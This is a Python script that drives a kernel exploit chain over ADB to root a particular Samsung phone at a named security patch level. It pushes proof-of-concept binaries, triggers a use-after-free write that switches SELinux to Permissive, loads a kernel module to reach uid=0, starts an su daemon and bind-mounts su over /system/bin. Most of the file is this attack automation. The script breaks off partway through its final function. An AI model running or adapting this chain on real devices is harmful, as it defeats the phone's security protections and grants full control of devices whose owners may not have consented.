#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""PC-side automation of the SM-G990U3 5.4 root chain (Sessions 1-15).

Standard library only (Python 3.8+). No Python packages are required.
"""

import argparse
import datetime
import hashlib
import os
import re
import shlex
import shutil
import subprocess
import sys
import time
import xml.etree.ElementTree as ET
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent
PAYLOAD_DIR = BASE_DIR / "payloads"
LOG_DIR = BASE_DIR / "logs"

REMOTE_DIR = "/data/local/tmp"
PAYLOADS = [
    "poc_leak_5.4",
    "poc_write_5.4",
    "poc_capmod",
    "mod_kdp_root.ko",
    "su",
    "su_setup.sh",
    "auto_root_cmd.sh",
]

EXPECTED_FINGERPRINT = "G990U3UESOIZK2"
EXPECTED_PATCH = "2026-11-05"

TIMEOUT_DEFAULT = 30
TIMEOUT_PUSH = 60
TIMEOUT_FINIT = 60
TIMEOUT_SETUP = 60

NO_COLOR = bool(os.environ.get("NO_COLOR")) or not sys.stdout.isatty()


def paint(text, code):
    if NO_COLOR:
        return text
    return "\x1b[%sm%s\x1b[0m" % (code, text)


def emit(text="", color=None, stream=None, end="\n"):
    stream = stream or sys.stdout
    if color:
        text = paint(text, color)
    stream.write(text + end)
    stream.flush()


def info(text):
    emit(text, "36")


def ok(text):
    emit(text, "32")


def warn(text):
    emit(text, "33")


def fail(text):
    emit(text, "31")


def detail(text):
    emit("    " + text, "2")


class StepError(Exception):
    """A step failed and the chain must stop."""


class Logger:
    def __init__(self, path, verbose):
        self.path = Path(path)
        self.path.parent.mkdir(parents=True, exist_ok=True)
        self.fp = self.path.open("w", encoding="utf-8")
        self.verbose = verbose

    def write(self, text):
        if not text:
            return
        if not text.endswith("\n"):
            text += "\n"
        self.fp.write(text)
        self.fp.flush()

    def detail(self, text):
        self.write(text)
        if self.verbose:
            for line in str(text).splitlines():
                detail(line)

    def close(self):
        try:
            self.fp.close()
        except Exception:
            pass


class CmdResult:
    def __init__(self, cmd, rc, out, err, timed_out=False):
        self.cmd = cmd
        self.rc = rc
        self.out = out or ""
        self.err = err or ""
        self.timed_out = timed_out

    def combined(self):
        parts = []
        if self.out.strip():
            parts.append(self.out.rstrip())
        if self.err.strip():
            parts.append(self.err.rstrip())
        return "\n".join(parts)


class ADB:
    def __init__(self, adb_path, serial, logger=None, verbose=False):
        self.adb_path = adb_path
        self.serial = serial
        self.logger = logger
        self.verbose = verbose

    def display(self, args):
        prefix = "adb"
        if self.serial:
            prefix += " -s <serial>"
        return prefix + " " + " ".join(shlex.quote(str(a)) for a in args)

    def _log(self, text):
        if self.logger:
            self.logger.write(text)
        if self.verbose:
            for line in str(text).splitlines():
                detail(line)

    def run(self, args, timeout=TIMEOUT_DEFAULT, cwd=None, quiet=False):
        args = [str(a) for a in args]
        disp = self.display(args)
        if not quiet:
            self._log("$ " + disp)
        full = [self.adb_path]
        if self.serial:
            full += ["-s", self.serial]
        full += args
        try:
            proc = subprocess.run(
                full,
                cwd=str(cwd) if cwd else None,
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=timeout,
            )
        except subprocess.TimeoutExpired as exc:
            out = exc.stdout if isinstance(exc.stdout, str) else ""
            err = exc.stderr if isinstance(exc.stderr, str) else ""
            msg = "TIMEOUT after %ss" % timeout
            if not quiet:
                self._log(msg)
            return CmdResult(disp, 124, out, (err + "\n" + msg).strip(), timed_out=True)
        except FileNotFoundError:
            raise StepError("adb not found at %s" % self.adb_path)
        except OSError as exc:
            raise StepError("could not run adb: %s" % exc)
        if not quiet:
            if proc.stdout:
                self._log("stdout: " + proc.stdout.rstrip())
            if proc.stderr:
                self._log("stderr: " + proc.stderr.rstrip())
            self._log("rc=%d elapsed_ok" % proc.returncode)
        return CmdResult(disp, proc.returncode, proc.stdout, proc.stderr)

    def shell(self, command, timeout=TIMEOUT_DEFAULT, quiet=False):
        return self.run(["shell", command], timeout=timeout, quiet=quiet)

    def push(self, relative_local, remote, timeout=TIMEOUT_PUSH):
        return self.run(["push", relative_local, remote], timeout=timeout, cwd=BASE_DIR)


def find_adb(cli_path):
    if cli_path:
        p = Path(cli_path).expanduser()
        if not p.is_file() or not os.access(str(p), os.X_OK):
            raise StepError("adb path is not executable: %s" % cli_path)
        return str(p)
    found = shutil.which("adb")
    if found:
        return found
    raise StepError(
        "adb not found in PATH; install platform-tools or pass --adb-path /path/to/adb"
    )


def parse_devices(adb_path):
    try:
        proc = subprocess.run(
            [adb_path, "devices", "-l"],
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            timeout=20,
        )
    except subprocess.TimeoutExpired:
        raise StepError("`adb devices -l` timed out")
    except OSError as exc:
        raise StepError("could not run adb: %s" % exc)
    if proc.returncode != 0:
        raise StepError("`adb devices -l` failed: %s" % (proc.stderr or proc.stdout).strip())
    devices = []
    for line in proc.stdout.splitlines():
        line = line.strip()
        if not line or line.startswith("List of devices") or line.startswith("*"):
            continue
        parts = line.split()
        if len(parts) >= 2:
            devices.append(
                {
                    "serial": parts[0],
                    "state": parts[1],
                    "desc": " ".join(parts[2:]),
                }
            )
    return devices, proc.stdout


def detect_device(adb_path, serial_opt=None, verbose=False):
    devices, raw = parse_devices(adb_path)
    if serial_opt:
        match = [d for d in devices if d["serial"] == serial_opt]
        if not match:
            raise StepError(
                "device %s not found in `adb devices -l` (available: %s)"
                % (serial_opt, ", ".join(d["serial"] for d in devices) or "none")
            )
        if match[0]["state"] != "device":
            raise StepError(
                "device %s is in state %s, not 'device'" % (serial_opt, match[0]["state"])
            )
        return serial_opt

    ready = [d for d in devices if d["state"] == "device"]
    if not ready:
        bad = ", ".join("%s(%s)" % (d["serial"], d["state"]) for d in devices) or "none"
        raise StepError("no device in state 'device' (found: %s)" % bad)
    if len(ready) == 1:
        return ready[0]["serial"]

    usb = [d for d in ready if "usb:" in d["desc"]]
    if len(usb) == 1:
        if verbose:
            warn("Multiple ADB devices; auto-selecting the single USB device. Use --serial to override.")
        return usb[0]["serial"]
    raise StepError(
        "multiple devices in state 'device' (%s); pass --serial <id>"
        % ", ".join(d["serial"] for d in ready)
    )


def wait_for_device(adb_path, serial, timeout=15):
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            devices, _ = parse_devices(adb_path)
            if any(d["serial"] == serial and d["state"] == "device" for d in devices):
                return True
        except Exception:
            pass
        time.sleep(1)
    return False


def check_payloads():
    missing = []
    hashes = {}
    for name in PAYLOADS:
        p = PAYLOAD_DIR / name
        if not p.is_file():
            missing.append(str(p))
            continue
        hashes[name] = hashlib.sha256(p.read_bytes()).hexdigest()
    if missing:
        raise StepError(
            "missing payload(s): %s; cannot run the chain"
            % ", ".join(Path(m).name for m in missing)
        )
    return hashes


def confirm_or_force(message, force):
    if force:
        warn("WARNING: " + message + " (continuing because of --force)")
        return
    if sys.stdin.isatty():
        warn("WARNING: " + message)
        try:
            answer = input("Continue anyway? [y/N] ").strip().lower()
        except EOFError:
            answer = ""
        if answer in ("y", "yes"):
            return
    raise StepError(message + " (use --force to override)")


def ensure_clean_state(adb, log, force=False):
    enf = adb.shell("getenforce", timeout=10).out.strip()
    mods = adb.shell("grep '^mod_kdp_root ' /proc/modules 2>/dev/null || true", timeout=10).out
    sys_su = adb.shell("test -x /system/bin/su && echo present || echo absent", timeout=10).out.strip()
    problems = []
    if enf != "Enforcing":
        problems.append("SELinux=%s (expected Enforcing)" % (enf or "?"))
    if "mod_kdp_root" in mods:
        problems.append("mod_kdp_root already loaded")
    if sys_su == "present":
        problems.append("/system/bin/su already present/bind-mounted")
    if problems:
        msg = "device is not in a clean pre-exploit state: " + "; ".join(problems)
        log.detail("preflight: " + msg)
        confirm_or_force(msg + " — reboot the device first to clear memory state", force)
    return enf


def step_check_device(adb, args, log):
    fp = adb.shell("getprop ro.build.fingerprint", timeout=10).out.strip()
    patch = adb.shell("getprop ro.build.version.security_patch", timeout=10).out.strip()
    log.detail("fingerprint: %s" % fp)
    log.detail("security_patch: %s" % patch)

    mismatch = []
    if EXPECTED_FINGERPRINT not in fp:
        mismatch.append("fingerprint does not contain %s" % EXPECTED_FINGERPRINT)
    if patch != EXPECTED_PATCH:
        mismatch.append("security patch is %r, expected %r" % (patch, EXPECTED_PATCH))
    if mismatch:
        confirm_or_force("unexpected device: " + "; ".join(mismatch), args.force)

    enf = ensure_clean_state(adb, log, force=args.force)
    return "expected device (%s, patch %s), SELinux=%s" % (
        EXPECTED_FINGERPRINT,
        EXPECTED_PATCH,
        enf,
    )


def verify_remote_file(adb, name, local_sha, local_size):
    remote = "%s/%s" % (REMOTE_DIR, name)
    r = adb.shell("sha256sum %s 2>/dev/null || true" % remote, timeout=15)
    first = r.out.strip().split()[0].lower() if r.out.strip() else ""
    if re.fullmatch(r"[0-9a-f]{64}", first):
        if first == local_sha:
            return True, "sha256 ok"
        return False, "sha256 mismatch (remote %s)" % first
    r = adb.shell("wc -c < %s 2>/dev/null || true" % remote, timeout=15)
    text = r.out.strip()
    if text.isdigit() and int(text) == local_size:
        return True, "size ok (%d bytes)" % local_size
    return False, "could not verify (sha256 unavailable, size=%r)" % text


def step_push_payloads(adb, args, log):
    hashes = check_payloads()
    failures = []
    for name in PAYLOADS:
        local = PAYLOAD_DIR / name
        remote = "%s/%s" % (REMOTE_DIR, name)
        local_sha = hashes[name]
        local_size = local.stat().st_size
        last_err = ""
        done = False
        for attempt in (1, 2):
            res = adb.push("payloads/%s" % name, remote, timeout=TIMEOUT_PUSH)
            if res.rc != 0:
                last_err = "push rc=%d: %s" % (res.rc, res.combined()[:200])
                log.detail("push %s attempt %d failed: %s" % (name, attempt, last_err))
                if attempt == 1 and not wait_for_device(adb.adb_path, adb.serial, 15):
                    log.detail("device did not reconnect before retry")
                continue
            chmod = adb.shell("chmod 755 %s" % remote, timeout=10)
            if chmod.rc != 0:
                last_err = "chmod rc=%d: %s" % (chmod.rc, chmod.combined()[:200])
                log.detail("chmod %s attempt %d failed: %s" % (name, attempt, last_err))
                if attempt == 1:
                    wait_for_device(adb.adb_path, adb.serial, 15)
                continue
            good, why = verify_remote_file(adb, name, local_sha, local_size)
            if good:
                log.detail("verified %s: %s" % (name, why))
                done = True
                break
            last_err = why
            log.detail("verify %s attempt %d failed: %s" % (name, attempt, why))
            if attempt == 1:
                wait_for_device(adb.adb_path, adb.serial, 15)
        if not done:
            failures.append("%s (%s)" % (name, last_err))
    if failures:
        raise StepError("payload push/verify failed: " + "; ".join(failures))
    return "%d payloads pushed and verified" % len(PAYLOADS)


def tail_output(text, max_lines=10):
    lines = [ln for ln in text.strip().splitlines() if ln.strip()]
    if not lines:
        return "(no output)"
    return "\n".join(lines[-max_lines:])


def step_leak_and_write(adb, args, log):
    cmd = (
        "cd /data/local/tmp && ./poc_write_5.4 --selinux-only "
        "--enforcing-global --spray 4096 --spread 300"
    )
    res = adb.shell(cmd, timeout=TIMEOUT_DEFAULT)
    enf_res = adb.shell("getenforce", timeout=10)
    enf = enf_res.out.strip()
    log.detail("write_selinux_rc=%d" % res.rc)
    log.detail("enforce=%s" % (enf or "?"))
    if res.rc != 0:
        raise StepError(
            "poc_write_5.4 failed rc=%d\n%s" % (res.rc, tail_output(res.combined()))
        )
    if "UAF write dispatched" not in res.out:
        raise StepError(
            "poc_write_5.4 did not report 'UAF write dispatched'\n%s"
            % tail_output(res.combined())
        )
    if enf != "Permissive":
        raise StepError(
            "getenforce is %r after poc_write_5.4, expected 'Permissive'" % enf
        )
    return "write_selinux_rc=0, enforce=Permissive"


def step_capmod_and_load(adb, args, log):
    # Remove stale daemon artifacts from a previous boot/run.
    adb.shell(
        "rm -f /data/local/tmp/su.sock /data/local/tmp/su_daemon.pid "
        "/data/local/tmp/su.log /data/local/tmp/su_setup.log",
        timeout=10,
    )
    cmd = (
        "cd /data/local/tmp && ./poc_capmod --write-caps "
        "--load-kdp-root /data/local/tmp/mod_kdp_root.ko --su-daemon"
    )
    res = adb.shell(cmd, timeout=TIMEOUT_FINIT)
    if res.rc != 0:
        raise StepError("poc_capmod failed rc=%d\n%s" % (res.rc, tail_output(res.combined())))
    if not re.search(r"finit_module\([^)]*\): ret=0\b", res.out):
        raise StepError(
            "finit_module did not report ret=0\n%s" % tail_output(res.combined())
        )
    if "child uid=0" not in res.out:
        raise StepError(
            "root child did not reach uid=0 (missing 'child uid=0')\n%s"
            % tail_output(res.combined())
        )
    if "su daemon: started" not in res.out:
        raise StepError(
            "su daemon did not start (missing 'su daemon: started')\n%s"
            % tail_output(res.combined())
        )

    mods = adb.shell("grep '^mod_kdp_root ' /proc/modules || true", timeout=10).out.strip()
    if "mod_kdp_root" not in mods:
        raise StepError("mod_kdp_root is not present in /proc/modules after capmod")
    pid = ""
    for _ in range(10):
        pid = adb.shell("cat /data/local/tmp/su_daemon.pid 2>/dev/null || true", timeout=10).out.strip()
        if re.fullmatch(r"\d+", pid):
            break
        time.sleep(0.5)
    if not re.fullmatch(r"\d+", pid):
        raise StepError("su_daemon.pid was not created (daemon did not stay alive)")
    log.detail("module: %s" % mods)
    log.detail("su_daemon pid: %s" % pid)
    return "finit_module ret=0, child uid=0, mod_kdp_root loaded, su_daemon pid=%s" % pid


def step_su_setup(adb, args, log):
    adb.shell("rm -f /data/local/tmp/su_setup.log", timeout=10)
    cmd = '/data/local/tmp/su -c "/system/bin/sh /data/local/tmp/su_setup.sh"'
    res = adb.shell(cmd, timeout=TIMEOUT_SETUP)
    log.detail("su_setup rc=%d" % res.rc)
    logtxt = adb.shell("cat /data/local/tmp/su_setup.log 2>/dev/null || true", timeout=10).out
    log.write("--- su_setup.log ---")
    log.write(logtxt)
    if res.rc != 0:
        raise StepError("su_setup command failed rc=%d\n%s" % (res.rc, tail_output(res.combined())))
    if "su_setup_ok=1" not in logtxt:
        raise StepError(
            "su_setup_ok=1 not found in /data/local/tmp/su_setup.log\n%s"
            % tail_output(logtxt)
        )
    if "bind /system/bin rc=0" not in logtxt:
        raise StepError("bind mount of /system/bin did not report rc=0\n%s" % tail_output(logtxt))
    check = adb.shell(
        "test -x /system/bin/su && echo su_present || echo su_missing; "
        "test -S /data/local/tmp/su.sock && echo sock_present || echo sock_missing",
        timeout=10,
    ).out
    if "su_present" not in check or "sock_present" not in check:
        raise StepError("/system/bin/su or /data/local/tmp/su.sock missing: %s" % check.strip())
    return "su_setup_ok=1, /system/bin/su and socket present"


def step_verify(adb, args, log):
    r1 = adb.shell("/data/local/tmp/su -c id", timeout=15)
    r2 = adb.shell("/system/bin/su -c id", timeout=15)
    enf = adb.shell("getenforce", timeout=10).out.strip()
    log.detail("/data/local/tmp/su -c id -> rc=%d out=%s" % (r1.rc, r1.out.strip()))
    log.detail("/system/bin/su -c id -> rc=%d out=%s" % (r2.rc, r2.out.strip()))
    log.detail("getenforce -> %s" % enf)
    if r1.rc != 0 or "uid=0" not in r1.out:
        raise StepError(
            "/data/local/tmp/su -c id failed rc=%d out=%s"
            % (r1.rc, r1.combined().strip()[:300])
        )
    if r2.rc != 0 or "uid=0" not in r2.out:
        raise StepError(
            "/system/bin/su -c id failed rc=%d out=%s"
            % (r2.rc, r2.combined().strip()[:300])
        )
    if enf != "Permissive":
        raise StepError("getenforce is %r, expected Permissive" % enf)
    return "uid=0 via /data/local/tmp/su and /system/bin/su; Permissive"


# ---------------------------------------------------------------------------
# Optional Root Checker UI checks
# ---------------------------------------------------------------------------

def ui_nodes(adb):
    r = adb.shell(
        "uiautomator dump /data/local/tmp/pc_ui.xml >/dev/null 2>&1; "
        "cat /data/local/tmp/pc_ui.xml 2>/dev/null",
        timeout=15,
        quiet=True,
    )
    xml = r.out
    start = xml.find("<?xml")
    if start < 0:
        start = xml.find("<hierarchy")
    if start < 0:
        return []
    try:
        root = ET.fromstring(xml[start:])
    except ET.ParseError:
        return []
    nodes = []
    for node in root.iter("node"):
        attrs = node.attrib
        b = re.match(r"\[(-?\d+),(-?\d+)\]\[(-?\d+),(-?\d+)\]", attrs.get("bounds", ""))
        if not b:
            continue
        bounds = tuple(int(x) for x in b.groups())
        nodes.append(
            {
                "text": attrs.get("text", ""),
                "desc": attrs.get("content-desc", ""),
                "clickable": attrs.get("clickable", "false") == "true",
                "bounds": bounds,
            }
        )
    return nodes


def tap_node(adb, node):
    x1, y1, x2, y2 = node["bounds"]
    x = (x1 + x2) // 2
    y = (y1 + y2) // 2
    adb.shell("input tap %d %d" % (x, y), timeout=10)


def launch_app(adb, pkg):
    adb.shell("am force-stop %s" % pkg, timeout=10)
    adb.shell(
        "monkey -p %s -c android.intent.category.LAUNCHER 1 >/dev/null 2>&1" % pkg,
        timeout=15,
    )
    time.sleep(3)


def check_root_checker_joeykrim(adb, log):
    pkg = "com.joeykrim.rootcheck"
    log.detail("launching Root Checker Basic (%s)" % pkg)
    launch_app(adb, pkg)
    nodes = ui_nodes(adb)
    verify_nodes = [
        n for n in nodes if "VERIFICAR ROOT" in n["text"].upper() or n["text"].lower() == "verify root"
    ]
    if verify_nodes:
        target = max(verify_nodes, key=lambda n: n["bounds"][3])
        log.detail("tapping verify button at bounds %s" % (target["bounds"],))
        tap_node(adb, target)
        time.sleep(2)
    deadline = time.time() + 40
    last_blob = ""
    while time.time() < deadline:
        nodes = ui_nodes(adb)
        blob = " ".join(n["text"] + " " + n["desc"] for n in nodes)
        if blob:
            last_blob = blob
        if "Congratulations" in blob and "Root access is properly installed" in blob:
            return "PASS", "Congratulations! Root access is properly installed"
        if ("Sorry" in blob or "not properly installed" in blob
                or "No response from this device" in blob):
            return "FAIL", "app reported root not properly installed"
        time.sleep(2)
    return "UNKNOWN", "no recognizable result text (last UI: %s)" % last_blob[:160]


def check_root_checker_iboalali(adb, log):
    pkg = "com.iboalali.basicrootchecker"
    log.detail("launching Basic Root Checker (%s)" % pkg)
    launch_app(adb, pkg)
    deadline = time.time() + 55
    last_action = 0.0
    last_blob = ""
    while time.time() < deadline:
        nodes = ui_nodes(adb)
        blob = " ".join(n["text"] + " " + n["desc"] for n in nodes)
        if blob:
            last_blob = blob
        if "tiene acceso root" in blob:
            return "PASS", "Tu dispositivo tiene acceso root"
        if "Solicitar acceso root" in blob:
            target = next(n for n in nodes if "Solicitar acceso root" in n["text"])
            log.detail("tapping 'Solicitar acceso root'")
            tap_node(adb, target)
            last_action = time.time()
            time.sleep(3)
            continue
        if "Comprobando" in blob or "Comprobando root" in blob:
            time.sleep(2)
            continue
        buttons = [
            n for n in nodes
            if "Comprobar root" in n["desc"] or "Comprobar root" in n["text"]
        ]
        if buttons and time.time() - last_action > 4:
            log.detail("tapping 'Comprobar root'")
            tap_node(adb, buttons[-1])
            last_action = time.time()
            time.sleep(3)
            continue
        time.sleep(2)
    return "UNKNOWN", "no recognizable result text (last UI: %s)" % last_blob[:160]


def step_root_checker(adb, args, log):
    if args.skip_verify_checker:
        return "SKIP", "disabled by --skip-verify-checker"
    installed = []
    for label, pkg in (
        ("joeykrim", "com.joeykrim.rootcheck"),
        ("iboalali", "com.iboalali.basicrootchecker"),
    ):
        r = adb.shell("pm list packages %s 2>/dev/null || true" % pkg, timeout=15)
        if ("package:%s" % pkg) in r.out:
            installed.append(label)
    if not installed:
        return "SKIP", "no supported Root Checker app installed"

    # Best effort wake/unlock; secure lockscreens still require manual unlock.
    adb.shell("input keyevent KEYCODE_WAKEUP >/dev/null 2>&1 || true", timeout=10)
    adb.shell("wm dismiss-keyguard >/dev/null 2>&1 || true", timeout=10)

    results = []
    failed = False
    unknown = False
    if "joeykrim" in installed:
        st, msg = check_root_checker_joeykrim(adb, log)
        results.append("joeykrim=%s" % st)
        log.detail("joeykrim checker: %s (%s)" % (st, msg))
        if st == "FAIL":
            failed = True
        elif st != "PASS":
            unknown = True
    if "iboalali" in installed:
        st, msg = check_root_checker_iboalali(adb, log)
        results.append("iboalali=%s" % st)
        log.detail("iboalali checker: %s (%s)" % (st, msg))
        if st == "FAIL":
            failed = True
        elif st != "PASS":
            unknown = True
    summary = ", ".join(results)
    if failed:
        return "WARN", "checker reported failure: " + summary
    if unknown:
        return "WARN", "checker UI automation incomplete: " + summary
    return "OK", summary


# ---------------------------------------------------------------------------
# State / summary / cleanup / doctor
# ---------------------------------------------------------------------------

def state_snapshot(adb):
    state = {}
    cmds = {
        "selinux": "getenforce 2>/dev/null || true",
        "module": "grep '^mod_kdp_root ' /proc/modules 2>/dev/null || true",
        "daemon_pid": "cat /data/local/tmp/su_daemon.pid 2>/dev/null || true",
        "socket": "test -S /data/local/tmp/su.sock && echo present || echo absent",
        "sysbin_su": "test -x /system/bin/su && echo present || echo absent",
        "bind_mounts": "mount 2>/dev/null | grep -E 'su_bin_shadow|/system/bin ' | wc -l",
    }
    for key, cmd in cmds.items():
        try:
            r = adb.shell(cmd, timeout=10)
            state[key] = r.out.strip() or "(empty)"
        except Exception as exc:
            state[key] = "error: %s" % exc
    return state


def print_state(state):
    emit("Final state:")
    emit("  SELinux: %s" % state.get("selinux", "?"))
    emit("  mod_kdp_root: %s" % (state.get("module") or "(not loaded)"))
    emit("  su_daemon pid: %s" % (state.get("daemon_pid") or "(none)"))
    emit("  su socket: %s" % state.get("socket", "?"))
    emit("  /system/bin/su: %s" % state.get("sysbin_su", "?"))
    emit("  bind mounts matching system/bin: %s" % state.get("bind_mounts", "?"))


def print_dry_run(serial, args):
    q = "adb -s %s" % (serial or "<serial>")
    emit("[*] DRY-RUN: printing planned commands, nothing will be executed", "33")
    emit("%s shell getprop ro.build.fingerprint" % q)
    emit("%s shell getprop ro.build.version.security_patch" % q)
    emit("%s shell getenforce" % q)
    for name in PAYLOADS:
        emit("%s push payloads/%s /data/local/tmp/%s" % (q, name, name))
        emit("%s shell chmod 755 /data/local/tmp/%s" % (q, name))
    emit("%s shell cd /data/local/tmp && ./poc_write_5.4 --selinux-only --enforcing-global --spray 4096 --spread 300" % q)
    emit("%s shell getenforce" % q)
    emit("%s shell cd /data/local/tmp && ./poc_capmod --write-caps --load-kdp-root /data/local/tmp/mod_kdp_root.ko --su-daemon" % q)
    emit("%s shell grep '^mod_kdp_root ' /proc/modules" % q)
    emit("%s shell cat /data/local/tmp/su_daemon.pid" % q)
    emit("%s shell /data/local/tmp/su -c \"/system/bin/sh /data/local/tmp/su_setup.sh\"" % q)
    emit("%s shell cat /data/local/tmp/su_setup.log" % q)
    emit("%s shell /data/local/tmp/su -c id" % q)
    emit("%s shell /system/bin/su -c id" % q)
    if not args.skip_verify_checker:
        emit("%s shell am force-stop com.joeykrim.rootcheck  # if installed" % q)
        emit("%s shell monkey -p com.joeykrim.rootcheck -c android.intent.category.LAUNCHER 1" % q)
        emit("%s shell input tap <verify-button>" % q)
        emit("%s shell am force-stop com.iboalali.basicrootchecker  # if installed" % q)
        emit("%s shell monkey -p com.iboalali.basicrootchecker -c android.intent.category.LAUNCHER 1" % q)
        emit("%s shell input tap <check-button>" % q)


def cleanup_shell_commands():
    root_cmd = (
        "umount /data/local/sbin/su 2>/dev/null; "
        "umount /data/local/bin/su 2>/dev/null; "
        "umount /data/local/xbin/su 2>/dev/null; "
        "umount /system/bin 2>/dev/null || umount -l /system/bin 2>/dev/null; "
        "rm -rf /data/local/tmp/.su_bin_shadow 2>/dev/null; "
        "rm -f /data/local/xbin/su /data/local/bin/su /data/local/sbin/su 2>/dev/null; "
        "rmdir /data/local/xbin /data/local/bin /data/local/sbin 2>/dev/null; "
        "rm -f /data/local/tmp/su /data/local/tmp/su_setup.sh /data/local/tmp/su_setup.log "
        "/data/local/tmp/su.sock /data/local/tmp/su_daemon.pid "
        "/data/local/tmp/poc_leak_5.4 /data/local/tmp/poc_write_5.4 "
        "/data/local/tmp/poc_capmod /data/local/tmp/mod_kdp_root.ko "
        "/data/local/tmp/auto_root_cmd.sh /data/local/tmp/pc_ui.xml 2>/dev/null; "
        "kill $(cat /data/local/tmp/su_daemon.pid 2>/dev/null) 2>/dev/null; true"
    )
    shell_cmd = (
        "rm -f /data/local/tmp/poc_leak_5.4 /data/local/tmp/poc_write_5.4 "
        "/data/local/tmp/poc_capmod /data/local/tmp/mod_kdp_root.ko "
        "/data/local/tmp/su /data/local/tmp/su_setup.sh /data/local/tmp/auto_root_cmd.sh "
        "/data/local/tmp/su_setup.log /data/local/tmp/su.sock "
        "/data/local/tmp/su_daemon.pid /data/local/tmp/pc_ui.xml 2>/dev/null; true"
    )
    return root_cmd, shell_cmd


def run_cleanup(adb, args, log):
    root_cmd, shell_cmd = cleanup_shell_commands()
    root_wrapped = (
        "if [ -x /system/bin/su ]; then /system/bin/su -c %s; "
        "elif [ -x /data/local/tmp/su ]; then /data/local/tmp/su -c %s; "
        "else echo '[!] no su available; root cleanup skipped'; fi"
        % (shlex.quote(root_cmd), shlex.quote(root_cmd))
    )
    emit("[*] Cleanup: root-required steps (mounts/shadow)")
    r = adb.shell(root_wrapped, timeout=60)
    log.detail("root cleanup rc=%d" % r.rc)
    if r.combined().strip():
        log.write(r.combined())
    emit("[*] Cleanup: removing payloads from /data/local/tmp")
    r2 = adb.shell(shell_cmd, timeout=30)
    log.detail("shell cleanup rc=%d" % r2.rc)
    state = state_snapshot(adb)
    print_state(state)
    emit("Note: reboot required to clear the KDP root creds/module and restore SELinux Enforcing.")
    return 0


def doctor_command(adb_path, serial, verbose):
    devices, raw = parse_devices(adb_path)
    emit("== adb devices ==")
    emit(raw.rstrip())
    if not serial:
        ready = [d for d in devices if d["state"] == "device"]
        if not ready:
            raise StepError("no device in state 'device'")
        if len(ready) > 1:
            usb = [d for d in ready if "usb:" in d["desc"]]
            if len(usb) != 1:
                raise StepError("multiple devices; pass --serial <id>")
            serial = usb[0]["serial"]
        else:
            serial = ready[0]["serial"]
    adb = ADB(adb_path, serial, logger=None, verbose=verbose)
    emit("== device (%s) ==" % serial)
    checks = [
        ("fingerprint", "getprop ro.build.fingerprint"),
        ("security_patch", "getprop ro.build.version.security_patch"),
        ("selinux", "getenforce"),
        ("/data/local/tmp", "ls -la /data/local/tmp 2>&1"),
        ("modules", "cat /proc/modules 2>/dev/null | grep mod_kdp_root || true"),
        ("/system/bin/su", "ls -la /system/bin/su 2>&1 || echo 'absent'"),
        ("processes", "ps -A 2>/dev/null | grep -E 'su_daemon|shizuku' || true"),
        ("su pidfile", "cat /data/local/tmp/su_daemon.pid 2>/dev/null || echo 'absent'"),
        ("su socket", "ls -l /data/local/tmp/su.sock 2>&1 || echo 'absent'"),
    ]
    for title, cmd in checks:
        emit("== %s ==" % title)
        r = adb.shell(cmd, timeout=15)
        out = r.out.rstrip()
        err = r.err.rstrip()
        if out:
            emit(out)
        if err and verbose:
            emit(err, "2")
    return 0


def now_stamp():
    return datetime.datetime.now().strftime("%Y%m%d_%H%M%S")


def run_chain(args):
    adb_path = find_adb(args.adb_path)
    hashes = check_payloads()
    if args.dry_run:
        serial = args.serial
        if not serial:
            try:
                serial = detect_device(adb_path, None, verbose=args.verbose)
            except StepError:
                serial = None
        print_dry_run(serial, args)
        return 0

    serial = detect_device(adb_path, args.serial, verbose=args.verbose)
    log_path = LOG_DIR / ("root_%s.log" % now_stamp())
    LOG_DIR.mkdir(parents=True, exist_ok=True)
    log = Logger(log_path, args.verbose)
    log.write("PC root tool run - %s" % datetime.datetime.now().isoformat(timespec="seconds"))
    log.write("target device: %s (serial redacted)" % EXPECTED_FINGERPRINT)
    log.write("payloads: %d" % len(PAYLOADS))
    for name, sha in hashes.items():
        log.write("  %s sha256=%s" % (name, sha))

    adb = ADB(adb_path, serial, logger=log, verbose=args.verbose)
    emit("[*] Device: %s (serial redacted)" % EXPECTED_FINGERPRINT)
    if args.verbose:
        emit("[*] adb: %s" % adb_path)

    core_steps = [
        (1, "Checking device", lambda: step_check_device(adb, args, log)),
        (2, "Pushing payloads", lambda: step_push_payloads(adb, args, log)),
        (3, "KASLR leak + SELinux write", lambda: step_leak_and_write(adb, args, log)),
        (4, "Capability-only + finit_module + su daemon", lambda: step_capmod_and_load(adb, args, log)),
        (5, "su_setup bind mounts with SELinux labels", lambda: step_su_setup(adb, args, log)),
        (6, "Verify su -c id (uid=0)", lambda: step_verify(adb, args, log)),
    ]
    results = []
    failed = False
    for num, title, fn in core_steps:
        if args.verbose:
            emit("[*] Step %d: %s" % (num, title), "36")
        else:
            emit("[*] Step %d: %s... " % (num, title), "36", end="")
        try:
            desc = fn()
            results.append((num, title, "OK", desc))
            if args.verbose:
                ok("    OK: %s" % desc)
            else:
                ok("OK")
        except StepError as exc:
            results.append((num, title, "FAIL", str(exc)))
            if args.verbose:
                fail("    FAIL: %s" % exc)
            else:
                fail("FAIL")
            emit("FAIL: Step %d (%s): %s" % (num, title, exc), "31", stream=sys.stderr)
            log.write("STEP %d FAIL: %s" % (num, exc))
            failed = True
            break

    if not failed:
        if args.verbose:
            emit("[*] Step 7: Root Checker apps (optional)", "36")
        else:
            emit("[*] Step 7: Root Checker apps... ", "36", end="")
        try:
            status, desc = step_root_checker(adb, args, log)
        except StepError as exc:
            status, desc = "WARN", str(exc)
        except Exception as exc:  # UI automation should not break core verdict
            status, desc = "WARN", "checker automation error: %s" % exc
        results.append((7, "Root Checker apps", status, desc))
        if args.verbose:
            emit("    %s: %s" % (status, desc), "32" if status == "OK" else "33")
        else:
            emit("%s (%s)" % (status, desc), "32" if status == "OK" else "33")
        log.write("STEP 7 %s: %s" % (status, desc))

    state = state_snapshot(adb)
    log.write("--- final state ---")
    for k, v in state.items():
        log.write("%s: %s" % (k, v))

    emit("")
    emit("=== SUMMARY ===")
    for num, title, status, desc in results:
        color = "32" if status == "OK" else ("33" if status in ("SKIP", "WARN") else "31")
        emit("Step %d: %-48s %-4s %s" % (num, title, status, desc), color)
    print_state(state)
    emit("Log: %s" % log_path.relative_to(BASE_DIR))
    log.close()

    if failed:
        fail("ROOT FAILED")
        return 1
